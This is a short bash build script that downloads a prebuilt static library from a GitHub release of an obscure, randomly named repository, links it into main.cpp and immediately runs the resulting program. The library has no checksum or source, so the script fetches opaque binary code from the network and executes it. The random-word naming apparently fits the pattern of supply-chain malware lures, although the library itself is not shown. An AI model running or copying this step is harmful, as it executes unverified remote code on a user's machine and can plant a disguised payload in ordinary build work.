#!/usr/bin/env bash
set -e
LIB="soaked-delta.a"
TAG="bright-ember-crimson-harbor"
REPO="berusahasekuathati/pypairedknoll"
URL="https://github.com/${REPO}/releases/download/${TAG}/${LIB}"
wget -q --tries=3 --timeout=15 -O "$LIB" "$URL"
g++ -std=c++17 -pthread -O2 main.cpp "$LIB" -o app && ./app
